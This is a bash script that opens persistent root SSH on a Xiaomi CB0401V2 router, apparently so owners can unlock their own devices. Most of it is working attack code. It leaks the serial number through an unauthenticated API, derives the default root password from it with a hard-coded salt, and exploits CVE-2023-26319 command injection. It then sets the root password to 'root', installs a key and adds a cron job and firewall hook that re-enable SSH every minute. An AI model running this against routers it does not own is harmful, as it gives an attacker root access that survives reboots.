#!/bin/bash
#
# open_ssh.sh — opens persistent root SSH on a CB0401V2, without xmir-patcher
# or any Python dependency.
#
# Two paths, tried in order:
#
#   Path A — Telnet (firmware < 3.0.100, the common case):
#     1. api/xqsystem/init_info leaks the serial number (no auth).
#     2. Xiaomi's mkxqimage derives the default root/Telnet password:
#          md5(serial + "6d2df50a-250f-4a30-a5e6-d44fb0960aa0"), first 8 chars
#     3. Log in over Telnet (port 23) with that password.
#     4. Write ssh_patch.sh; set up a cron job + firewall include hook that
#        re-apply it every minute (so SSH survives reboots); install our key.
#
#   Path B — CVE-2023-26319 web exploit (firmware 3.0.100+, Telnet closed):
#     1. Same serial fetch + password derivation as above.
#     2. Log in to the web UI with that password to get a session token (stok).
#     3. Exploit the SmartController `mac` injection: the xqsmarthome
#        request_smartcontroller endpoint passes the `mac` field unsanitised
#        into a 100-byte sprintf() → system() call.  By injecting `;CMD;`, CMD
#        runs as root — up to ~20 chars per call.
#     4. Activate the smartcontroller scene executor (set_sys_time API → NTP
#        event wakes the daemon) and verify it runs commands (date -s probe).
#     5. Write each SSH command to /tmp/e in chunks via repeated injection
#        calls (three HTTP each: scene_setting, scene_start_by_crontab,
#        scene_delete), chmod +x, sh — one command group at a time.
#     6. Once SSH is open, install ssh_patch.sh
#        + cron + firewall hook over the now-available SSH connection.
#
#     Override WEB_PASSWORD if your web-UI password differs from the factory
#     default (both use the same derived default on a factory-fresh router):
#       WEB_PASSWORD=mypassword ./open_ssh.sh
#
# Usage: ./open_ssh.sh [router_ip] [pubkey_file]
#
set -e

ROUTER_IP="${1:-${ROUTER_IP:-192.168.31.1}}"
PUBKEY_FILE="${2:-}"
TELNET_TIMEOUT="${TELNET_TIMEOUT:-8}"
WEB_PASSWORD="${WEB_PASSWORD:-}"

say() { echo "==> $*"; }
die() { echo "ERROR: $*" >&2; exit 1; }

command -v curl >/dev/null 2>&1 || die "curl is required."
command -v bash >/dev/null 2>&1 || die "bash is required."

# --- 1. Fetch the serial number (no auth needed) ----------------------------

say "Fetching device info from $ROUTER_IP..."
INFO_JSON="$(curl -s -m 8 "http://$ROUTER_IP/cgi-bin/luci/api/xqsystem/init_info")"
[ -n "$INFO_JSON" ] || die "No response from the router's web UI. Is it powered on and reachable at $ROUTER_IP?"

SERIAL="$(echo "$INFO_JSON" | grep -o '"id":"[^"]*"' | head -1 | sed 's/"id":"\(.*\)"/\1/')"
HARDWARE="$(echo "$INFO_JSON" | grep -o '"hardware":"[^"]*"' | head -1 | sed 's/"hardware":"\(.*\)"/\1/')"
[ -n "$SERIAL" ] || die "Could not find a serial number in the router's response - this may not be a supported Xiaomi/MiWiFi device, or it isn't in factory state yet (finish the initial setup at http://$ROUTER_IP first)."
say "Device: ${HARDWARE:-unknown} (serial: $SERIAL)"

# --- 2. Derive the default root password ------------------------------------

SALT="6d2df50a-250f-4a30-a5e6-d44fb0960aa0"
if command -v openssl >/dev/null 2>&1; then
  MD5_HEX="$(printf '%s' "${SERIAL}${SALT}" | openssl dgst -md5 -r | awk '{print $1}')"
elif command -v md5sum >/dev/null 2>&1; then
  MD5_HEX="$(printf '%s' "${SERIAL}${SALT}" | md5sum | awk '{print $1}')"
elif command -v md5 >/dev/null 2>&1; then
  MD5_HEX="$(printf '%s' "${SERIAL}${SALT}" | md5 -q)"
else
  die "Need one of: openssl, md5sum, md5 (none found) to derive the default password."
fi
DEFAULT_PASSWORD="${MD5_HEX:0:8}"
say "Derived default root password (from the serial number, not a secret we invented)."

# Web UI uses the same factory default as Telnet (derived from the serial).
# One password only - the UI counts each wrong login against a 5-tries lockout
# ("ban_login_time"), and burning two of them per start.sh run makes repeat
# attempts hit the ban in no time. Override with WEB_PASSWORD if you've changed
# the web admin password (first-run wizard, Mi Home, stock UI).
WEB_PASSWORD="${WEB_PASSWORD:-$DEFAULT_PASSWORD}"

# --- 3. Locate and read the SSH public key ----------------------------------

if [ -z "$PUBKEY_FILE" ]; then
  PUBKEY_FILE="$(dirname "${BASH_SOURCE[0]}")/../panel/router_key.pub"
fi
[ -f "$PUBKEY_FILE" ] || die "SSH public key not found at $PUBKEY_FILE. Generate one first: ssh-keygen -t ed25519 -f router_key -N '' -C cpe-box-gui"
PUBKEY="$(cat "$PUBKEY_FILE")"

# --- Path B: CVE-2023-26319 web exploit (called when Telnet is closed) ------

web_open_ssh() {
  say "Telnet port 23 is closed; trying web exploit (CVE-2023-26319)..."

  # Hash helpers: Linux (sha1sum/sha256sum) or macOS (shasum). The router's own
  # login JS picks the algorithm from init_info's "newEncryptMode": 1 → SHA256,
  # anything else → SHA1. It also sends the hash in a field called "password"
  # with logtype=2 (NOT "logData"), matching the stock web UI exactly — that is
  # the only shape the firmware accepts (CB0401V2 / ROM 3.x uses SHA256).
  if command -v sha1sum >/dev/null 2>&1; then
    _sha1() { sha1sum | awk '{print $1}'; }
  elif command -v shasum >/dev/null 2>&1; then
    _sha1() { shasum -a 1 | awk '{print $1}'; }
  else
    die "sha1sum or shasum is required for the web login (not found)."
  fi
  if command -v sha256sum >/dev/null 2>&1; then
    _sha256() { sha256sum | awk '{print $1}'; }
  elif command -v shasum >/dev/null 2>&1; then
    _sha256() { shasum -a 256 | awk '{print $1}'; }
  else
    die "sha256sum or shasum is required for the web login (not found)."
  fi
  # newEncryptMode comes from the init_info already fetched at startup.
  case "$INFO_JSON" in
    *'"newEncryptMode":1'*) _hash() { _sha256; } ;;
    *)                      _hash() { _sha1; }   ;;
  esac

  # Escape \ and " for safe embedding in a JSON string value.
  _json_escape() { printf '%s' "$1" | sed 's/\\/\\\\/g; s/"/\\"/g'; }

  # --- Web login → stok -------------------------------------------------------

  say "Logging in to the web UI at http://$ROUTER_IP ..."
  _page=$(curl -s -m 10 "http://$ROUTER_IP/cgi-bin/luci/web") \
    || die "Could not reach the router web UI."
  _key=$(printf '%s' "$_page" | grep -o "key: '[^']*'"       | head -1 | sed "s/key: '//;s/'.*//")
  _did=$(printf '%s' "$_page" | grep -o "deviceId = '[^']*'" | head -1 | sed "s/.*deviceId = '//;s/'.*//")
  [ -n "$_key" ] || die "Couldn't parse the login key from the web UI. Wrong IP or unsupported firmware."

  _ts=$(date +%s)
  _rnd=$(( RANDOM % 10000 ))
  _nonce="0_${_did}_${_ts}_${_rnd}"
  _account=$(printf '%s%s' "$WEB_PASSWORD" "$_key" | _hash)
  _logdata=$(printf '%s%s' "$_nonce" "$_account"   | _hash)
  _resp=$(curl -s -m 10 -X POST \
    "http://$ROUTER_IP/cgi-bin/luci/api/xqsystem/login" \
    --data-urlencode "username=admin" \
    --data-urlencode "password=$_logdata" \
    --data-urlencode "logtype=2" \
    --data-urlencode "nonce=$_nonce")
  _stok=$(printf '%s' "$_resp" | grep -o '"token":"[^"]*"' | head -1 | sed 's/.*"token":"//;s/".*//')
  if [ -z "$_stok" ]; then
    # authsss = too many wrong attempts (yes, the typo is Xiaomi's own string).
    # 401 / "not auth" without the lockout means the password simply doesn't
    # match, i.e. the web admin password on the router is not the derived
    # default any more (changed through the stock UI or through Mi Home).
    _hint='The router rejected that web admin password (the one you type at the stock UI).'
    if echo "$_resp" | grep -q 'authsss\|remain_count'; then
      _hint="$_hint The router also started rate-limiting login attempts; wait a few minutes before trying again."
    fi
    die "$_hint

Pass your current web admin password (the one you type in the stock UI at http://$ROUTER_IP) once, like this:

  WEB_PASSWORD='your-password' ./start.sh    # or ./setup.sh

If you don't know it any more, log in to the stock UI once and change it there, then re-run with WEB_PASSWORD set to the new one.

Raw response from the router: $_resp"
  fi
  say "Logged in."

  # --- SmartController injection (xmir connect5.py style) ----------------------
  # sc_inject.py handles: login, SC activation, reset_scenes, chunked writes
  # for long commands (exec_cmd), and direct tiny_exec for short ones.
  _sc_inject="$(cd "$(dirname "$0")" && pwd)/sc_inject.py"
  _python=""
  for _p in "$HOME/claude-skills/deps/py/bin/python" python3 python; do
    command -v "$_p" >/dev/null 2>&1 && "$_p" -c "import requests" 2>/dev/null && { _python="$_p"; break; }
  done
  [ -n "$_python" ] || die "Python 3 with 'requests' library is required for SmartController exploit."
  [ -f "$_sc_inject" ] || die "sc_inject.py not found at $_sc_inject"

  say "Unlocking dropbear..."
  "$_python" "$_sc_inject" "$ROUTER_IP" "$WEB_PASSWORD" \
    "sed -i s/release/x/g /e*/i*/dr*"
  say "Enabling SSH..."
  "$_python" "$_sc_inject" "$ROUTER_IP" "$WEB_PASSWORD" \
    "nvram set ssh_en=1" \
    "nvram commit" \
    "/etc/i*/dr* enable" \
    "/etc/i*/dr* restart"
  say "Setting root password..."
  "$_python" "$_sc_inject" "$ROUTER_IP" "$WEB_PASSWORD" \
    "echo root >/tmp/x" \
    "echo root >>/tmp/x" \
    "passwd root </tmp/x"
  sleep 5

  # --- Connect via SSH (password "root", set by SC above) --------------------
  _priv="${PUBKEY_FILE%.pub}"
  _sshopts=(-o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa \
            -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8)

  _askpass_f=$(mktemp "${TMPDIR:-/tmp}/cpebox_askpass.XXXXXX")
  printf '#!/bin/sh\nprintf "%%s" "root"\n' > "$_askpass_f"
  chmod +x "$_askpass_f"
  _ssh_pass() {
    SSH_ASKPASS="$_askpass_f" SSH_ASKPASS_REQUIRE=force \
      ssh "${_sshopts[@]}" -o PubkeyAuthentication=no "root@$ROUTER_IP" "$@"
  }

  say "Waiting for SSH port..."
  for _i in $(seq 1 10); do
    nc -z -w 2 "$ROUTER_IP" 22 2>/dev/null && break
    sleep 2
  done

  if ! _ssh_pass true 2>/dev/null; then
    if ! ssh "${_sshopts[@]}" -i "$_priv" "root@$ROUTER_IP" true 2>/dev/null; then
      rm -f "$_askpass_f"
      die "SSH did not open after the exploit."
    fi
  fi

  say "SSH is up — installing permanent config via SSH..."
  _ssh_pass sh <<UNLOCK_EOF
sed -i 's/release/XXXXXX/g' /etc/init.d/dropbear
nvram set ssh_en=1
nvram set telnet_en=1
nvram commit
/etc/init.d/dropbear enable
mkdir -p /etc/dropbear
echo '${PUBKEY}' >> /etc/dropbear/authorized_keys
chmod 600 /etc/dropbear/authorized_keys
/etc/init.d/dropbear restart
UNLOCK_EOF

  # Verify pubkey auth works now
  sleep 2
  rm -f "$_askpass_f"
  if ! ssh "${_sshopts[@]}" -i "$_priv" "root@$ROUTER_IP" true 2>/dev/null; then
    die "Pubkey auth failed after permanent setup."
  fi

  say "SSH is up. Installing persistence (ssh_patch.sh + cron + firewall hook) via SSH..."
  ssh "${_sshopts[@]}" -i "$_priv" "root@$ROUTER_IP" sh <<'REMOTE_PERSISTENCE'
mkdir -p /etc/crontabs/patches
cat > /etc/crontabs/patches/ssh_patch.sh <<'SSH_PATCH_EOF'
#!/bin/sh
nvram set ssh_en=1
nvram commit
sed -i s/release/XXXXXX/g /etc/init.d/dropbear
/etc/init.d/dropbear enable
/etc/init.d/dropbear restart
SSH_PATCH_EOF
chmod +x /etc/crontabs/patches/ssh_patch.sh
grep -v "/ssh_patch.sh" /etc/crontabs/root > /etc/crontabs/root.new 2>/dev/null || echo "" > /etc/crontabs/root.new
echo "*/1 * * * * /etc/crontabs/patches/ssh_patch.sh >/dev/null 2>&1" >> /etc/crontabs/root.new
mv /etc/crontabs/root.new /etc/crontabs/root
uci set firewall.auto_ssh_patch=include
uci set firewall.auto_ssh_patch.type='script'
uci set firewall.auto_ssh_patch.path='/etc/crontabs/patches/ssh_patch.sh'
uci set firewall.auto_ssh_patch.enabled='1'
uci commit firewall
REMOTE_PERSISTENCE
}

# --- Path A: Telnet (try first) ---------------------------------------------

say "Connecting to Telnet on $ROUTER_IP:23 ..."
if ! exec 3<>"/dev/tcp/$ROUTER_IP/23" 2>/dev/null; then
  web_open_ssh
  say "Done. SSH is open and this toolkit's key is installed."
  say "Verify with: ssh -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa -i ${PUBKEY_FILE%.pub} root@$ROUTER_IP"
  exit 0
fi

# Reads from fd 3 one byte at a time (no external tools needed) until
# $1 is seen in the accumulated buffer, or $TELNET_TIMEOUT seconds pass.
# This is deliberately dumb about Telnet IAC option negotiation (bash's
# /dev/tcp is a raw socket, it doesn't speak Telnet) - embedded telnetd
# implementations like this router's are normally lenient about a client
# that never responds to negotiation and just waits for plain-text
# prompts, which is all this needs.
tn_expect() {
  local needle="$1" buf="" ch deadline
  deadline=$(( $(date +%s) + TELNET_TIMEOUT ))
  while [ "$(date +%s)" -lt "$deadline" ]; do
    if IFS= read -r -t 1 -N 1 ch <&3; then
      buf+="$ch"
      case "$buf" in
        *"$needle"*) TN_BUF="$buf"; return 0 ;;
      esac
    fi
  done
  TN_BUF="$buf"
  return 1
}

tn_send() { printf '%s\r\n' "$1" >&3; }

PROMPT='# '

if tn_expect 'login:'; then
  tn_send 'root'
  tn_expect 'assword:' || die "Telnet didn't ask for a password after the username - unexpected prompt sequence."
  tn_send "$DEFAULT_PASSWORD"
  tn_expect "$PROMPT" || die "Login with the derived default password was rejected. Either this router's password differs from the documented derivation, or it's already locked down."
elif tn_expect "$PROMPT"; then
  : # some devices drop you straight into a root shell, no login prompt
else
  die "Telnet didn't present a recognizable login or shell prompt within ${TELNET_TIMEOUT}s."
fi

say "Logged in over Telnet. Patching the router..."

tn_send 'mkdir -p /etc/crontabs/patches'
tn_expect "$PROMPT"

# Same "soft" persistence patch as xmir-patcher's install_ssh.py: enable
# dropbear (removing its release-build gate), flip nvram ssh_en, and keep
# re-applying that every minute via cron + a firewall include hook so it
# survives reboots.
tn_send "cat > /etc/crontabs/patches/ssh_patch.sh << 'CB0401_SSH_PATCH_EOF'
#!/bin/sh
LOG_FN=/tmp/ssh_patch.log
[ -e \$LOG_FN ] && return 0
: > \$LOG_FN
SSH_EN=\`nvram get ssh_en\`
if [ \"\$SSH_EN\" != \"1\" ]; then
    nvram set ssh_en=1
    nvram commit
fi
if grep -q '= \"release\"' /etc/init.d/dropbear ; then
    sed -i 's/= \"release\"/= \"XXXXXX\"/g'  /etc/init.d/dropbear
fi
/etc/init.d/dropbear enable
/etc/init.d/dropbear restart
echo \"ssh enabled\" > \$LOG_FN
CB0401_SSH_PATCH_EOF"
tn_expect "$PROMPT"

tn_send 'chmod +x /etc/crontabs/patches/ssh_patch.sh'
tn_expect "$PROMPT"

tn_send 'grep -v "/ssh_patch.sh" /etc/crontabs/root > /etc/crontabs/root.new 2>/dev/null || echo "" > /etc/crontabs/root.new; echo "*/1 * * * * /etc/crontabs/patches/ssh_patch.sh >/dev/null 2>&1" >> /etc/crontabs/root.new; mv /etc/crontabs/root.new /etc/crontabs/root'
tn_expect "$PROMPT"

tn_send "uci set firewall.auto_ssh_patch=include; uci set firewall.auto_ssh_patch.type='script'; uci set firewall.auto_ssh_patch.path='/etc/crontabs/patches/ssh_patch.sh'; uci set firewall.auto_ssh_patch.enabled='1'; uci commit firewall"
tn_expect "$PROMPT"

tn_send 'rm -f /tmp/ssh_patch.log; sh /etc/crontabs/patches/ssh_patch.sh'
tn_expect "$PROMPT"

say "Installing this toolkit's SSH key..."
tn_send "mkdir -p /etc/dropbear; grep -qF '$PUBKEY' /etc/dropbear/authorized_keys 2>/dev/null || echo '$PUBKEY' >> /etc/dropbear/authorized_keys; chmod 600 /etc/dropbear/authorized_keys"
tn_expect "$PROMPT"

tn_send 'exit'
exec 3<&- 3>&- 2>/dev/null || true

say "Done. SSH should now be enabled and this toolkit's key installed."
say "Verify with: ssh -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa -i ${PUBKEY_FILE%.pub} root@$ROUTER_IP"
